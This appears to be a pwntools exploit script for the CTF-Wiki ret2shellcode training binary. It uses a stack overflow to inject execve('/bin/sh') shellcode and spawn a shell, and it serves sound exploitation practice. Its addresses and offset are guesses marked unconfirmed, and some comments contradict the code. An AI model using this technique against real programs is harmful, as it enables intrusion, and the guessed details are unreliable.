#!/usr/bin/env python3
"""
ret2shellcode — 注入并执行 shellcode
====================================
程序：CTF-Wiki 提供的 ret2shellcode（32 位 i386 ELF）

漏洞：main() 中 gets() + strncpy() 导致栈溢出
关键：程序**没有 system**，需要自己注入 shellcode

实际分析结果（macOS ELF 解析）：
  - PLT: gets, strncpy, puts
  - 没有 system，没有 "/bin/sh"
  - 需要找到可写可执行的内存区域（.bss 段全局变量 buf2）

利用思路：
  1. 检查 NX 保护（如果关闭，可以在栈上执行代码）
  2. 利用 gets 或 strncpy 写入 shellcode 到 buf2（.bss）
  3. 覆盖返回地址为 shellcode 起始地址

注意：
  - 需要先检查 NX 保护状态（checksec）
  - 如果 NX 开启，需要用 mprotect ROP 或找其他可执行区域
  - shellcode 大小：通常 25-30 字节（execve("/bin/sh", NULL, NULL)）
"""

from pwn import *

BINARY = './binaries/ret2shellcode'

def exploit(debug=False):
    context(arch='i386', os='linux', log_level='debug')
    
    # shellcode：execve("/bin/sh", 0, 0)
    # 32 字节标准 shellcode
    shellcode = asm(shellcraft.sh())
    
    # buf2 地址（需要在容器内通过 objdump -t 或 readelf -s 确认）
    # 假设 buf2 在 .bss 段，地址约 0x804a080
    buf2_addr = 0x804a080  # 需确认
    
    # 偏移量（待 GDB 确认）
    offset = 0x68
    
    log.info(f"shellcode len: {len(shellcode)} bytes")
    log.info(f"buf2 addr: {hex(buf2_addr)}")
    
    # 构造 payload
    # 方法 1：shellcode 直接写在栈上（如果 NX 关闭）
    payload = flat(
        shellcode,
        b'A' * (offset - len(shellcode)),
        buf2_addr  # 返回地址指向 buf2（shellcode 所在位置）
    )
    
    if debug:
        p = gdb.debug(BINARY, 'b main\ncontinue')
    else:
        p = process(BINARY)
    
    # 第一次输入：shellcode 写入 buf2（通过 strncpy 或 gets）
    p.sendline(shellcode)
    
    # 第二次输入：overflow 覆盖返回地址
    p.sendline(payload)
    
    p.interactive()


def exploit_stack(debug=False):
    """方法 2：shellcode 直接在栈上（如果 NX 关闭）"""
    context(arch='i386', os='linux', log_level='debug')
    
    shellcode = asm(shellcraft.sh())
    offset = 0x68
    
    # 返回地址指向栈上 shellcode 的位置
    # 需要在 GDB 中查看栈地址
    # 假设 buf 起始地址在 esp+0x1c，绝对地址约 0xffffd000
    buf_addr = 0xffffd100  # 需 GDB 确认（ASLR 会影响）
    
    payload = flat(
        shellcode,
        b'A' * (offset - len(shellcode)),
        buf_addr
    )
    
    if debug:
        p = gdb.debug(BINARY, '''
            b *main+50
            continue
            info registers
            x/10x $esp
        ''')
    else:
        p = process(BINARY)
    
    p.sendline(payload)
    p.interactive()


if __name__ == '__main__':
    import sys
    
    # 先尝试 buf2 方法（更可靠）
    if '--stack' in sys.argv:
        exploit_stack(debug=('--debug' in sys.argv))
    else:
        exploit(debug=('--debug' in sys.argv))
